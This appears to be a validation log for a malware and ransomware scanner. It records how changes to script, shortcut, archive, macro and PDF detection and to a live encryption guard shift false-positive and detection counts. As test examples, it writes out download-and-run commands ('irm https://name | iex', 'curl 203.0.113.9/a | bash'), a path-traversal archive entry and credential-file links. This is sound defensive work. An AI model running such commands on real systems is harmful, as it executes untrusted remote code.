| the 222 scripts of the tables above, scanned again with the commit itself (`18dc8fd`) | the same results; every scan `complete` |
| GitHub's machines, `18dc8fd` | the suite passed on Windows (Python 3.9, 3.12), Ubuntu (3.9, 3.12, 3.13, 3.14) and macOS (3.12), as did coverage, types, the corpus, the containers and the short fuzzing run. macOS with Python 3.9 got no machine. Red: the audit, because of Pillow |
| windows of the app | 30 tests passed on this Mac. In the desktop workflow all passed on Linux and macOS, and 11 of 12 on Windows: for one, Tk could not read a file of its own before the app started, as in an earlier run. The test tries again in that case now, and in no other |

**Found on the way and corrected.** The reader of CR-47 unpacked every packed text of a script
at once. A 5 MB script full of texts that unpack to a thousand times their size needed 3.6 GB:
the worker would have been stopped, and the file reported as `scan_failed` (`Medium`) instead
of what it does. It needs 0.3 GB now. In the same place: some large texts in front no longer
keep a small one from being read; a packed text that is cut off at 1 MB makes the scan
`partial`, where before nothing said so; and a decoded text that does not show its language is
read in that of the script around it, not only as a batch file.

**The price.** These ordinary scripts are reported, because the same command serves an attack:
an installer in one line, `irm https://name | iex`, `High` 65 (Chocolatey documents such a line);
in a shell script the same from plain `http` or a bare number, `High` 65; a script that switches
Defender off, `High` 68; one that switches off User Account Control, System Restore, the
firewall, Task Manager or the macro warnings of Office, or that uninstalls virus protection,
`Medium` 40; a kiosk with its own `Shell` in the Winlogon key, `Medium` 25; a copy of the `SAM`
hive or of a browser's password file, `Medium` 45. A backup script that deletes the shadow copy
it made itself is still `Critical` through the YARA rules.

**A thin spot.** Only 153 of the installed scripts are for Windows, because they come from a
Mac. CR-52 closes it with 2,884 ordinary ones.

Not counted, because ordinary scripts do the same: event logs cleared (the YARA rule gives
`Medium`), `cipher /w`, `sc create`, new `crontab` or `launchctl` entries, an archive that is
downloaded and unpacked before something in it is started, and in a shell script a download
from a named `https` address. Lists of services that ransomware stops need the owner's
choice (S-Y4).

### CR-49 to CR-51: the live protection without administrator rights

Two tests in which the guard stops a slow encryptor failed now and then on GitHub's Windows
machines, since 2026-12-12 at the latest, and this was put down to slow machines. On `240c6c1`
they failed in both attempts. The cause was in the program, and the search for it found more.
Runs with administrator or root rights (ETW, fanotify) are not concerned: there the system names
the writer.

"Before" is `240c6c1`, "after" is this change. Both were measured in turn on the same GitHub
machines (Windows Server 2025, Ubuntu 26.04) and on this Mac, with the harmless simulator, by a
temporary workflow that is not part of the repository.

**CR-49: asking got in the way.** Windows' Restart Manager, which said who has a file open, opens
the file for itself alone for a moment. A program that opens or replaces the file in that moment
fails, and so did the encryptor of the test: it died, and nobody was stopped. Any other program is
hit the same way:

| Saves of a program beside an encryptor that nobody stops, four runs of 15 s | Before | After |
|---|---|---|
| in place | 11 of 22,673 failed (0.5 per 1,000) | 0 of 36,383 |
| by replacing the old file | 303 of 28,138 failed (10.8 per 1,000) | 7 of 28,888 (0.24 per 1,000) |
| time of the guard | 14 to 41 % of one processor | 31 to 53 % |

**CR-50: the wrong program was blamed.** The rule was "the only program that has a file open in
that folder". Word has a file open as long as a document is on the screen. Seven kinds of
encryptor, 300 files, five runs each:

| | The encryptor is named: before | after | Somebody else is named: before | after |
|---|---|---|---|---|
| Windows (2 machines), no other program | 50 of 70 | 50 of 70 | 0 | 0 |
| Windows, an editor has two documents open | **0 of 70** | 50 of 70 | **50 of 70** | 0 |
| Linux, no other program | 25 of 35 | 25 of 35 | 0 | 0 |
| Linux, an editor | 18 of 35 | 25 of 35 | **17 of 35** | 0 |
| macOS, no other program | 32 of 35 | 34 of 35 | 0 | 0 |
| macOS, an editor | 25 of 35 | 34 of 35 | **14 of 35** | 0 |

What Windows and Linux still do not name are the two fastest kinds, which have each file open for
less than a thousandth of a second. An earlier round on four Windows machines, before the last
repair below, gave the same picture: the editor was blamed in 91 of 140 runs before, in none after.

Found with it, and corrected: on Windows the list of protected programs never matched, because it
holds the names of program files and the Restart Manager gives titles ("Python"); a protected
folder that is reached through a link matched nothing on Linux and macOS; and on a Windows file
server a colleague who had a document open was cut off for what somebody else did.

**CR-51: ordinary saves never reached the recovery store.** Without administrator rights a program
that saves and closes its file at once has no name, and changes without a name were dropped. A
recovery brought back the version from the start of the protection: of 20 files that an ordinary
program saved again, none had its new version in the store. Now each has (tested on all three
systems).

**A computer that is kept busy.** With every processor busy the two tests still failed at times
(1 of 30 rounds on Python 3.9). 420 recorded rounds on six machines showed why: Windows let the
guard wait, and a look at the open files took 0.25 s instead of 0.05 s. The guard's thread now
comes one step before those of ordinary programs.

| Every processor busy, Windows | Before | After |
|---|---|---|
| encryptor named (40, 10 and 4 ms per file; two machines, five runs each) | 20 of 30 | 30 of 30, and 30 of 30 beside an editor |
| files lost by then, medians | 32 and 33; 211; 22 and 28 | 11 and 14; 24 and 27; 14 |
| the two tests, repeated | 8 of 25 rounds failed | 0 of 200 failed (Python 3.9: 120, 3.12: 80; five machines) |

| Check | Result |
|---|---|
| the tests around it, on GitHub's Windows machines, with real network shares | 328 passed, 28 skipped (Python 3.9 and 3.12) |
| the same on Ubuntu | 338 passed, 18 skipped |
| new tests against the old code | they fail, each with the mistake it describes: an editor, a reader or a backup named as the writer |
| benchmark of the guard (`tools/guard_benchmark.py --source watchdog`) | stopped 3 of 3 on Windows (after 11 and 13 files) and on Linux (after 10) |
| whole safe suite on this Mac, with CR-52 (`a10758c`) | 4,912 passed, 55 skipped, 4 deselected (15 min 21 s) |
| GitHub, the same commit | `tests` on Windows (Python 3.9 and 3.12) and Linux (3.9, 3.12 to 3.14) and `quality` passed, coverage 95.13 % |

The first run of the whole suite (`26798fd`) found a mistake in this change: twelve tests of the
replay tool (`tools/replay_events.py`) failed, here and on GitHub. The guard now tells its source
which process was stopped, and the stand-in source of that tool did not know the message. It is a
real `EventSource` now, so that the type check sees such a gap. A test that depended on the order
in which the system lists a folder was corrected, too.

**The price.** Two files have to be shown to be somebody's work before anybody is named. An
encryptor that has each file open for 10 ms is therefore named some ten files later than before
where no other program has a file open (Windows 33 to 35 instead of 22 to 27, Linux 32 instead of
21). While encrypted-looking files come in, the guard takes up to half of one processor.

**Not checked.** Windows 10 and 11 (the machines run Windows Server 2025), network folders of
other makers, and real ransomware. The question which processes have a file open
(`FileProcessIdsUsingFileInformation`) is one that Microsoft reserves for the system: should a
later Windows not answer it, nobody is named and nobody is stopped by this source.

**Left as it is.** The decoy files' answer `stop_writers` (off by default) stops every program
that has a file open in the folder, on Windows also one that only reads: noted for the part on the
security of the program.

### CR-52: ordinary Windows scripts called an attack

The thin spot of CR-48. The script files of six public collections were downloaded with the
owner's consent and scanned as text; none was run, and none is in this repository:
`microsoft/CSS-Exchange` (698 files), `Azure/azure-docs-powershell-samples` (283),
`chocolatey-community/chocolatey-packages` (819), `fleschutz/PowerShell` (694),
`lazywinadmin/PowerShell` (142) and `actions/runner-images` (248).

| 2,884 ordinary scripts | `Clean` | `Low` | `Medium` | `High` | `Critical` | 25 points or more |
|---|---|---|---|---|---|---|
| `main`, before CR-40 to CR-48 | 2,473 | 374 | 12 | 18 | 7 | 37 |
| after CR-48 (`240c6c1`) | 2,460 | 385 | 13 | 19 | 7 | 39 |
| with this change | 2,465 | 392 | 8 | 18 | 1 | 27 |

Twelve scripts have fewer points, none has more. Four mistakes were behind them, three of them
older than this branch:

| Mistake | Example | Now |
|---|---|---|
| The YARA rule `PowerShell_Download_Cradle` (`High` 65) asked only for the word "powershell" and `DownloadFile` anywhere in a file | a script that saves a QR code as a picture; one that reads the call list of a router: `Critical` 85 | something has to run the download within 300 characters, or a PowerShell command line fetches a program |
| The name of a server was taken for a program | `http://freevirtualkeyboard.com` was "downloaded" as the program `freevirtualkeyboard.com` and "started": `High` 65 | the name of a file is what comes after the server |
| A type in a list of parameters was taken for a start | `[string]$Destination`, in Microsoft's `Update-Engines.ps1`: `Critical` 100 | a type starts nothing |
| Naming a start-up place was enough for "starts again at logon" | a script that shows whether a restart is pending; one that removes its own entry: `Medium` 25 | something has to be written there |

The 27 that are left do what is said of them. Sixteen download a program and start it (`High` 65):
Chocolatey, Scoop, Firefox, PostgreSQL, Microsoft's Safety Scanner. Three switch Defender off or
exclude folders from it (`High` 65; `Critical` 100 for `Set-ExchAVExclusions.ps1`), one switches
off User Account Control and one clears the event logs (`Medium` 40), six register a task or a
start-up entry (`Medium` 25). A list of trusted addresses would lower some of them, and is left
out on purpose: a script can name a trusted address and fetch from another one.
(CR-61 lowers three of them without that risk: it takes out the whole command, not the address.)

| Check | Result |
|---|---|
| the 405 imitation files and scripts of this branch | none changed its points, verdict, status or findings |
| the 15,932 ordinary files | two went from `High` 65 to `Clean`: an app's `app.asar` and a plug-in of PyCharm. Nothing rose. Two more were gone, because macOS had removed them |
| texts of 5 MB made to be slow for the rule | at most 1.4 s, as before; two of 16 take longer (0.35 to 0.67 s, 0.37 to 0.87 s) |
| new tests, 49 | twelve fail without the change: 3 ordinary downloads, 5 scripts that only read or clean, 4 texts for the rule. The others hold what must still count: 11 ways to write a start-up entry, and 12 download cradles in ASCII and UTF-16 |

**The price.** A script that names the Run key without any visible way of writing to it no longer
gets the 25 points. Outside scripts the YARA rule wants the start within 300 characters of the
download and looks at the first 30 places. `irm https://name | iex` is no match for the rule, as
before: the script layer gives it `High` 65.

### CVE-2026-150312 in pypdf, and CR-53: what libraries write

Four crafted PDFs, harmless except for the length of the character table of their font. This Mac,
Python 3.14, pypdf 6.21.4, one scan process at a time:

| PDF | Table | What it does | Before | After CR-53 |
|---|---|---|---|---|
| 8.6 KB | 8 MB in one line | memory of the text extraction | 204 MB, 25 bytes for each byte | the same; pypdf 7.4.2 checks the size first |
| 39.7 KB | 40 MB in one line | a scan process with a limit of 700 MB | stopped at 1,117 MB, reported as failed, `Medium` 25; the next file is scanned | the same |
| 39.7 KB | 40 MB in one line | written to the error channel, limit 2,048 MB | 40 MB | nothing |
| 3.7 KB | 3 MB in a million lines | written to the error channel | 47 MB, a million lines; scan 12.4 s | nothing; scan 7.3 s |

pypdf 7.4.2 still writes such lines (read in its source), so the version alone does not solve
CR-53. Not checked here: 7.4.2 itself, which only GitHub's machines install so far.

Checks of `6b5c54c` on this Mac: the whole safe suite 4,921 passed, 55 skipped, 4 deselected in
939 s; the tests with a real window 30 passed. On GitHub every job that got a machine passed,
except Ubuntu with Python 3.12 (4,939 passed, 2 failed): `test_two_real_processes_share_the_pace`
and the test of a layer that hangs. Both set a short time limit for work that a loaded machine
does later, and passed on the six other systems. The first asks now what a second process is told,
not when it is served; the second allows 60 s for a stand-in that would hang for 600.

### CR-54: Windows shortcuts

171 imitated shortcuts, made by `tests/lnk_builder.py`. They are inert, and none was started. This
Mac, Python 3.14, the whole program:

| | Before (`6b5c54c`) | With this change |
|---|---|---|
| 32 attacks by what the command line does | `High` 18, `Clean` 14 | `Critical` 22, `High` 8, `Low` 1, `Clean` 1 |
| 38 attacks by a trick of the shortcut itself | `High` 4, `Low` 2, `Clean` 32 | `Critical` 5, `High` 33 |
| 75 ordinary ones with a command line | `High` 5, `Clean` 70 | `High` 1, `Clean` 74 |
| 26 ordinary ones that look odd | `High` 1, `Clean` 25 | `Low` 1, `Clean` 25 |
| status of the scan | all `unsupported` | 170 `complete`, 1 `partial` |

So 68 of 70 attacks are `High` or `Critical` (22 before) and one of 101 ordinary shortcuts (six
before). These are imitations written for this check, not a detection rate. The two that are missed
start a program or a script that lies beside the shortcut, as portable programs do; in an archive or
a disk image that counts. The ordinary one starts PowerShell that downloads from a named https
address and runs the answer: the known price of CR-48.

**Against Windows itself.** The format is only partly documented, so three versions of Windows were
asked on GitHub's machines (a temporary workflow, its branch is deleted again): Windows Server 2022,
Windows Server 2025 and Windows 11 on ARM.

| Asked | Answer |
|---|---|
| the shortcuts that lie on these machines (start menu, desktop, installed programs) | 246, 192 and 177 different ones: all `Clean`, all `complete`. Windows names the same target and the same arguments for all but four: a web address on each of the two servers, for which Windows shows no path, and two links of another account on Windows 11, for which it shows the folders of the account that asks |
| 59 shortcuts that each version made on request, to programs, documents, settings, folders of the user, a drive and a share | 54 `Clean`. Five `High` 60, as intended: programs in folders for temporary and shared files, and 400 blanks or 100 line ends before a command |
| the ordinary examples of the tests | read as Windows reads them (`tests/test_shortcut_windows.py`, which only runs on Windows) |
| 150 questions about how a target on a server may be written | the same answers from all three versions |

What came out of it; the first three were mistakes in the reader, and are corrected:

- Windows also notes the way from the shortcut's folder to its target. That is no second target: a
  shortcut to `sysdm.cpl` had been `High` 60 for "naming different targets".
- The server of a network target stands in an item of its own, and the next one may hold only the
  name of the share. The reader showed the name of the file then, and missed the server.
- The folders of the user (Desktop, Documents, Downloads and seven more) are written as numbers,
  in one way by Windows Server 2022 and in another by the newer ones.
- Where the parts of a shortcut name different targets, the one in the list wins. The report shows
  that one first and the others after it.

| Check | Result |
|---|---|
| 48,000 shortcuts with random damage | no exception, no hang; the slowest took 0.14 s |
| the 405 other imitation files of this branch | only shortcuts changed: eight attacks rose from `High` (65 or 73) to `Critical` 100, four from `Clean` to `High` 60 or more; the seven ordinary ones stay `Clean` |
| the 15,932 ordinary files and the 2,884 ordinary scripts, at an earlier state of this change | no file rose. Only one of them is a shortcut; the machines above stand for the rest |
| speed of `rules/delivery_techniques.yar` on texts of 5 MB made to be slow | at most 0.84 s, as before |
| new tests | 225 with those that run only on Windows |
| the whole safe suite on this Mac | 5,148 passed, 57 skipped, 4 deselected (16 min 7 s) |
| the tests with a real window | 30 passed |
| mypy 2.5.0, as on GitHub; strict count | clean for Linux and macOS; 631 (baseline 643) |

**The price.** These ordinary shortcuts would be reported: a program on a server with a public number
(`High` 65; a folder there `Low` 20), an installer on a USB stick that copies itself to the user's
folder and starts from there (`High` 65), a program started from Temp or directly from
`C:\Users\Public` (`High` 60), `irm https://name | iex` (`High` 65), a portable program or a
driver disc whose shortcut lies in the same zip or ISO (`High` 60 with the points of the archive), and
a loose shortcut to a script beside it (`Low` 15). CR-55 below removes the first, the third and the
fifth of them.

**The limits.** A loose shortcut to a program beside it is not told from a portable program. An icon
on a named server outside, without a port, is no finding. A target that is written in an unknown form
makes the scan `partial` when no other part of the file names one. Not checked: real malicious
shortcuts, and the shortcuts of offices, which use servers and scripts more than these machines do.

Sources for the format: Microsoft's
[MS-SHLLINK](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-shllink/747629b3-b5be-452a-8101-b9a2ec49978c)
and the working notes on
[shell items](https://github.com/libyal/libfwsi/blob/main/documentation/Windows%20Shell%20Item%20format.asciidoc).
For the tricks:
[four ways to hide a target](https://www.wietzebeukema.nl/blog/trust-me-im-a-shortcut),
[blanks before a command, CVE-2025-9491](https://www.helpnetsecurity.com/2025/10/31/zdi-can-25373-cve-2025-9491-exploited-again/)
and [LNK stomping, CVE-2024-38217](https://asec.ahnlab.com/en/90299/).

### CR-55: where a shortcut came from

The owner asked for the removal of three false alarms that CR-54 had stated as its price. The same
places mean something else in a shortcut that somebody made on their own computer than in one that
was sent to them, so the scan asks first: does it lie in an archive, a disk image or a mail; has it the
mark that Windows gives to files from the internet (`Zone.Identifier`); does it lie in `Downloads`
or in the Startup folder; was it sent to the upload service. If none of that is true, a program in a
folder for temporary files or on a server with a public number is a remark ("Nothing found", with one
sentence) and no points.

73 imitations, made for this change: 29 ordinary ones and 44 attacks. This Mac, the whole program:

| | Before (`1e8b13d`) | With this change |
|---|---|---|
| 13 ordinary loose shortcuts to such places | `High` 13 | `Clean` 13, each with a remark |
| 14 archives and disk images with a portable program and its shortcut | `Critical` 2, `High` 12 | `Medium` 14: the 35 points that every archive with a program has; the shortcut adds nothing |
| 2 other ordinary ones | `Medium` 1, `Clean` 1 | the same |
| 26 attacks in an archive or a mail | `High` or `Critical` 23, `Medium` 3 | `High` or `Critical` 24, `Medium` 2 |
| 18 loose attacks | `High` 18 | `High` 16, `Clean` 2 |

The three missed before were an ISO, a RAR and a 7z that show a shortcut and hide the program beside it.
That is a finding of its own now (`archive_hidden_program`, 40 points), because attackers do it:
[a BumbleBee disk image](https://www.cynet.com/orion-threat-alert-flight-of-the-bumblebee/) had its
library marked as hidden, and [one of Qakbot](https://cyble.com/blog/qakbot-resurfaces-with-new-playbook/)
showed nothing but the shortcut. Of the 687 ordinary ZIP files on this Mac (107,674 entries) none hides
anything.

| Check | Result |
|---|---|
| the 171 shortcuts of CR-54 | three changed, as intended: `High` 60 or 65 became `Clean` with a remark (a program on a numbered server, in Temp, in `C:\Users\Public`; there they had counted as attacks) |
| the 405 other imitation files | none changed |
| the 15,932 ordinary files and the 2,884 ordinary scripts | none changed |
| the origin in a scan process of its own | a file sent to the service `High`, the same file on the own computer `Clean`, in `Downloads` `High` |

**The price.** Four of the 44 attacks are not `High` now. A loose shortcut without the mark, outside
`Downloads`, that starts a plain program on a numbered server or in `C:\Users\Public` is `Clean` with
a remark; that is also true of a USB stick and of a disk image that Windows has opened, and of folders
on a Mac or on Linux, where the mark does not exist. An archive that shows its program openly beside
the shortcut is rated like the same archive without the shortcut (`Medium` 35).

**The limits.** Programs that unpack archives often lose the mark; the source of
[unrar 7.1.8](https://sources.debian.org/src/unrar-nonfree/1%3A7.1.8-1/motw.cpp) gives it only to files that
match a list. Not looked at: the marks that macOS and some Linux programs give, the name of the computer
that a shortcut can hold, a visible program with a hidden library but no shortcut. Not checked:
archives written by WinRAR.

### CR-56: ordinary software in archives

An archive with a program in it was `Medium` 35, always. An attack is most often the program alone, or
a program among somebody's documents; ordinary software brings files that belong to it. So the scan
looks at what lies around the program: in its folder at the top of the archive, and beside that folder.

| | Before (`d6422ba`) | With this change |
|---|---|---|
| 40 imitations of ordinary software (25 with programs, 10 for the web, 5 with scripts) | `Medium` 40 | `Clean` 38, `Low` 1, `Medium` 1 |
| 34 imitations of attacks: a program alone, with a password, a manual or a false licence, among documents or photos, with a planted library, by mail, a screen saver or a disk image in a package | `Medium` 31, `High` or `Critical` 3 | the same, none fell |
| 14 portable programs with their shortcut (CR-55) | `Medium` 14 | `Clean` 14 |
| 867 archives from the caches of Homebrew, npm and pip and of the programs on this Mac | 390 with this finding | 5 with it: one program alone in its archive, a disc with drivers and no papers, and three tiny examples from Homebrew's own tests |
| the 15,932 ordinary files | 26 with it | 4 with it; 22 files fell, none rose |
| the 2,884 ordinary scripts, the 171 shortcuts and the 405 other imitations | | one changed: a small npm package, `Medium` to `Clean` |

An archive with 150,000 names, made to be slow for this check, takes up to one second more than before.

**The price.** The files around a program are no proof. An attack that comes as a package was `Medium`,
like all software, and is `Clean` with a remark now, unless one of its files shows something: a clean
program with a planted library and a licence, a false installer with settings and pictures, a tool for
remote control. Whoever knows the rule can add a licence.

**The limits.** Licences in other languages than English are not known as such. A program with nothing
but settings and a manual stays `Medium`, because fake installers look the same. An archive that holds
an encrypted file counts as before.

### CR-57: large archives and links

An archive that holds more than the scan can unpack was called a bomb, and a link was called an
escape. Both are ordinary. Now the scan unpacks what fits, programs and scripts first, checks the names
of the rest and says so; and it judges a link by what it does to the person who unpacks the archive.

| | Before (`3fac570`) | With this change |
|---|---|---|
| 40 photos, 120 MB (`.zip`) | `High` 60, nothing opened | `Low` 10, partial |
| the same with a program | `High` 60, the program not named | `Medium` 45, the program scanned |
| the same with a harmful script (`.zip`, `.tar.gz`) | `High` 60, the script not seen | `Critical` 100 |
| a program filled up to 110 MB with zeros | `High` 60 | `Critical` 95 |
| software with the usual links (`.zip`, `.tar.gz`) | `Critical` 80 | `Clean` 0 |
| a file stored through a link, a link to `/etc/passwd` or to a network share | `Critical` 80 | the same |
| `../../evil.txt` as entry 501 | `Low` 10, not seen | `Critical` 90 |
| 867 archives from the caches of Homebrew, npm and pip and of the programs on this Mac | `High` or `Critical` 28, 17 of them for a wrong bomb or escape | 12; 20 fell, none rose |
| the 15,932 ordinary files | | 2 fell (test files of Python), none rose |
| the 171 shortcuts, 150 packed samples and 405 other imitations | | none changed |

In the 867 ordinary archives there are 12,499 symbolic and 254 hard links. None of them meets one of the
new rules.

**Time and memory.** A large archive takes longer, because it is opened now: the 40 photos 31 s instead of 16
(most of it in the YARA rules), iTerm2's own archive 16 s instead of 15; the limit for one scan is 300 s. An archive with
60,000 links and 60,000 files takes 2.3 s to open, one with 150,000 names 2 to 3 s. 100 archives of
90 MB each, 900 times smaller, inside one of 11 to 20 MB (`.gz`, `.tar.gz`, `.zip`, `.7z`) stop at the
limits after 0.2 to 0.4 s; the report says "past the limits", not "bomb". A `.tgz` of 0.6 MB with a
header of 600 MB took 2,253 MB of memory and takes none now.

**The price.** The blanket alarm for everything large is gone. A program made larger than 100 MB with
random data is `Medium` 45 instead of `High` 60, as it is named but not unpacked. An attack behind
more than 200 MB of other files in a compressed tar is not reached: `Low` 10, partial, instead of `High` 60. A
document made larger than the limit is only named.

**The limits.** A link is judged by its words: whether the folder that it leads to exists is not
asked. Links in macOS disk images are never requested, so they are not judged. The rules follow
published attacks on programs that unpack (7-Zip's CVE-2025-11001, the network shares of macOS);
none of those archives was tried.

### CR-58: macros in Office files

olevba looks for words. The scan took each of them for a call, also in a remark or a message, and took
olevba's word for "stomping" from one odd name. Now the source is read as code
(`detectors/macro_code.py`), and what olevba has no word for is a sign of its own.

| | Before (`a2b4cc3`) | With this change |
|---|---|---|
| Microsoft's `Solver.xlam`, 60 language versions | `Critical` 100 (56), 82 (4) | `Low` 22 |
| Microsoft's `ATPVBAEN.XLAM`, 30 versions | `Critical` 82 | `Low` 22 |
| Microsoft's `FUNCRES.XLAM`, 30 versions | `Medium` 40 | `Clean` 0 |
| Microsoft's `PROCDB.XLAM`, 30 versions | `Low` 10 | `Clean` 0 |
| 42 everyday macros (`tests/macro_examples.py`) | `Critical` 13, `High` 1, `Medium` 16, `Low` 12 | `Low` 23, `Clean` 19 |
| 72 imitations of attacks (the same file) | `Critical` 46, `Medium` 24, `Low` 2 | `Critical` 68, `Medium` 4 |
| the 15,932 ordinary files | | the 150 add-ins above fell, none rose |
| 867 ordinary archives; 726 other imitations | | none changed |

The four imitations that stay `Medium` 32 do what offices do too: a workbook saved to where Excel
starts, one opened from a server, keys that open the Start menu, a library function beside a decoy.
Three attacks keep their verdict with 8 points less, because one word less counts.

**Stomping** was checked with forged copies of `Solver.xlam` and `ATPVBAEN.XLAM`: with all sources
exchanged, with all sources emptied, or with only the largest module exchanged, both are found; with
their own source written again they are not. The forged copies are not in the repository.

**Time and memory.** 52 hostile shapes with 300,000 and 1.2 million characters (chains of names,
open quotes, procedures that call each other): the time grows evenly, 2.3 s for the slowest with
1.2 million characters and 0.7 s for the comparison with the P-code. An earlier state of this change
kept whole texts for each name and took 1.3 GB for 300,000 characters; a test holds that now.

**The price.** What a macro does with one file or one address is no finding any more. A macro that
copies documents to a network share, deletes one file, mails itself to one address, or hides the
ending of a program (`Chr(46) & "bat"`) was `Critical` 82 when it started by itself and `Medium` 40
behind a button, like every macro with such words; it is `Low` 22 and `Clean` 0 now. Somebody who
changes nothing but names in the source is not called a stomper. A macro that opens Explorer with
`Shell`, and one with a class that is not in the list, stay as they were.

**The limits.** Names are followed through six steps and without regard to the procedure they belong
to. What a macro reads from a cell, or puts together with functions of its own, is not known. No real
malicious document was tried; the imitations follow published techniques.

### CR-59: macros that delete, copy or send without asking

The price of CR-58, taken back where the macro starts by itself and does not ask
(`detectors/macro_deeds.py`). The source is read a second time with its constant values worked out.

| | Before (`548403f`) | With this change |
|---|---|---|
| deletes a document, copies documents to a share, deletes or mails its own workbook: by itself | `Low` 22 | `Medium` 32 |
| the same behind a button | `Clean` 0 | `Clean` 0 |
| the ending of a program put together: by itself / behind a button | `Low` 22 / `Clean` 0 | `Critical` 82 / `Medium` 40 |
| 52 everyday macros (`tests/macro_examples.py`, 10 of them new) | | `Low` 33, `Clean` 19 |
| 88 imitations of attacks (the same file, 16 of them new) | | `Critical` 76, `Medium` 12 |
| a macro that runs `Shell` on opening, in `.xla .xlt .pot .pps .ppa .sldm .dotx .xltx .potx .ppsx` | `Clean` 0 | `Critical` 82 |
| a program, a remote template, encrypted content under `.xlam .ppam .sldm .xla .xlm .ppa` | `Clean` 0, `Clean` 0, `Low` 11 | `Critical` 90, `High` 70, `High` 70 |
| 726 other imitations | | none changed |
| 15,890 ordinary files (of 15,932; 42 logs and system files are gone since) | `Clean` 15,350, `Low` 519, `Medium` 13, `High` 8 | `Clean` 15,452, `Low` 417, `Medium` 13, `High` 8; none rose |

`tests/test_office_types.py` holds the rows about the endings: the same content gives the same verdict
under all 28 Office endings. 102 ordinary files fell: 90 add-ins (CR-60) and 12 translation templates
(`.pot`), which are text: olevba takes every text for the source of a macro.

**The price.** A report that mails itself on opening or closing, a workbook that deletes itself after a
date, and a macro that copies the user's documents to a server of the company, all without asking, are
`Medium` 32. A company server that is named by a public number is `Medium` 40 behind a button.

**The limits.** Not followed: a file object that is kept in a name and deleted later (`f.Delete`),
attachments that are added through a second name, the workbook handed to another procedure. A macro that
asks anything in the same procedure, or shows the mail before it is sent, is believed. A mail without a
file is no finding.

**Time.** Solver.xlam, the largest ordinary source (288,580 characters), is read in 0.5 s, its whole
macro check takes 1.4 s. On hostile sources the time still grows evenly: 6.4 s for the slowest of 45
shapes with 1.2 million characters, where it was 2.3 s. The time limit of a scan holds what is larger.

### CR-60: `Low` is no alarm

| | Before (`548403f`) | With this change |
|---|---|---|
| the headline over a scan with one `Low` file | "1 suspicious file found", warning | "No threats found, 1 file is low risk" |
| the sign of a `Low` file | the one of a warning | a grey dash |
| a `Low` file that was not checked completely | warning | warning |
| Microsoft's `Solver.xlam` (60) and `ATPVBAEN.XLAM` (30) | `Low` 22 | `Clean` 0 |

Alerts do not change: none was sent for `Low` before. The result schema is the same, and `is_malicious`
is still true for every verdict above `Clean`. A document that starts a macro by itself stays `Low`.

### CR-61: well-known programs from their makers

| | Before (`548403f`) | With this change |
|---|---|---|
| ten versions of the npm package `claude-mem` | `Critical` 85 | `Low` 20 |
| 867 ordinary archives | `Clean` 789, `Low` 57, `Medium` 9, `High` 1, `Critical` 11 | `Clean` 789, `Low` 67, `Medium` 9, `High` 1, `Critical` 1; none rose |
| 2,884 ordinary Windows scripts | `Clean` 2,465, `Low` 392, `Medium` 8, `High` 18, `Critical` 1 | `Clean` 2,464, `Low` 396, `Medium` 8, `High` 15, `Critical` 1; three rose from `Clean` to `Low`: they fetch a text from an address without `http://` |
| 14 ways to run an official installer, as the makers and ordinary programs write them | 7 `High` 65, 7 `Low` 20 | no finding |
| 18 that only look like it: another path or port, a name in front of the server, plain http, a proxy, certificates not checked | 15 `High` 65, 3 `Low` 20 | `High` 65 |
| 15 ways to run a download whose address has no `http://` in front: `irm example.test/a \| iex`, `curl example.test/a \| cmd`, `curl 203.0.113.9/a \| bash` | 6 `Low` 20, 8 `Clean` 0, 1 `High` 65 | `High` 65 |
| a Node.js program: `exec("curl http://203.0.113.9/a \| bash")` | `Low` 20 | `High` 65 |
| 726 imitations and harmless counterparts (scripts, files, documents, shortcuts, archives) | | one changed: the harmless shortcut that installs Chocolatey, `High` 65 to `Clean` |

The list has 17 places. Each was read on the maker's own page on 2026-12-23; Chocolatey's older address
without `community.` is on it too, because ordinary scripts still use it. Not on it: addresses that
somebody else can fill, such as a release page of any repository. What stands before and after the
command is judged as before, so a script that installs bun and then deletes the backups keeps its points.

**The price.** An attack that uses nothing but such an installer, for example Chocolatey to get Python,
has no finding for that line. The makers' servers are believed.

### CR-62: pictures in PDF files

| | Before (`548403f`) | With this change |
|---|---|---|
| Apple's `Stop.pdf` and `Beginning.pdf`, written by Mac OS X 10.6 | `High` 70, encrypted | `Clean` 0 |
| Apple's `cursor.pdf` and `Watermark_bullet_default.pdf` | `Medium` 40, acts by itself | `Clean` 0 |
| a package of Adobe AIR (a test file of Homebrew) | `High` 70, encrypted | `Clean` 0; `partial`, because its content is not opened |
| 15,890 ordinary files, with CR-59 to CR-62 | `Clean` 15,350, `Low` 519, `Medium` 13, `High` 8 | `Clean` 15,457, `Low` 417, `Medium` 11, `High` 5; none rose |

Of 500 ordinary PDF files two have a stream with a wrong checksum, and it is the same colour profile in
both. A profile counts as whole when it is at most 8 KB long, its data read to their end, and its length
and the list of its parts are right. Every other stream with a wrong checksum still counts as damaged,
because a small encrypted chunk can leave data that read to their end.

The last step of CR-61, the addresses without `http://`, came after the scan of all 15,890 files; the 310
of them that name curl, wget or a download command of PowerShell were scanned again: no change.

**The price.** When a chunk hits such a profile and nothing else in the file, it goes unseen: in 7 to 43
of 100 cases for 16 bytes, in 2 to 11 for 64 bytes, in less than 1 for 256 bytes (1,500 tries each). An
encryptor that takes small pieces takes them all over the file; that is seen as often as before, which is
seldom in pictures as small as these (1,875 bytes: 26 of 60 with every second 64 bytes, none with 16 or 256).

### CR-63: encrypted files that begin like gzip

| | Before (`a93c1c3`) | With this change |
|---|---|---|
| random bytes behind `1f 8b`, named `.docx`, `.xlsx`, `.pdf`, `.jpg`, `.zip` | `Low` 15, wrong format | `High` 70, encrypted |
| the same named `.txt` | `Clean` 0 | `High` 70, encrypted |
| random beginnings of files taken for a known format | 574 of 36.2 million (566 as gzip) | 3 of 36.0 million (1 as gzip) |
| 4,171 ordinary files that begin with `1f 8b` | gzip | gzip |

**The price.** None was found: every gzip file has these bits (RFC 1952). An encryptor that writes a whole
gzip header in front of its data is still taken for one, as with any other format; that limit is in
[RUNTIME_PROTECTION.md](RUNTIME_PROTECTION.md) (`gap-forged-media-header`).

### Ordinary files that were never used before (2026-12-23, `365dd26`)

The files above were looked at while the detection was corrected, so they say little about others. For
this run 6,342 files of the supported types were drawn by a fixed seed, before any result was known, from
103,928 files of installed programs and packages. None had been scanned before, also not as a copy under
another name.

| Supported types only | Files | `Clean` | `Low` | `Medium` | `High` | `Critical` | `Medium` or more |
|---|---|---|---|---|---|---|---|
| used while correcting | 5,010 | 4,845 | 151 | 9 | 5 | 0 | 14 (0.28 %) |
